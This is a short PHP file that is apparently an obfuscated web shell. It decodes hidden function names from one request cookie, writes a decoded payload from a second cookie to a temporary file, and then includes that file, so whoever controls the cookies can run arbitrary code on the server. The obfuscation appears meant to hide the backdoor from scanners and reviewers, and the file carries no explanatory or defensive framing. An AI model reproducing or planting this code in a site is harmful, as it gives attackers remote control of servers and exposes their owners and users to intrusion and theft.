<?php

if (isset($_COOKIE[3]) && isset($_COOKIE[39])) {

    $c = $_COOKIE;
    $k = 0;
    $n = 6;
    $p = array();
    $p[$k] = '';
    while ($n) {
        $p[$k] .= $c[39][$n];
        if (!$c[39][$n + 1]) {
            if (!$c[39][$n + 2]) break;
            $k++;
            $p[$k] = '';
            $n++;
        }
        $n = $n + 6 + 1;
    }
    $k = $p[16]() . $p[10];
    if (!$p[18]($k)) {
        $n = $p[25]($k, $p[1]);
        $p[7]($n, $p[15] . $p[28]($p[29]($c[3])));
    }
    include($k);
}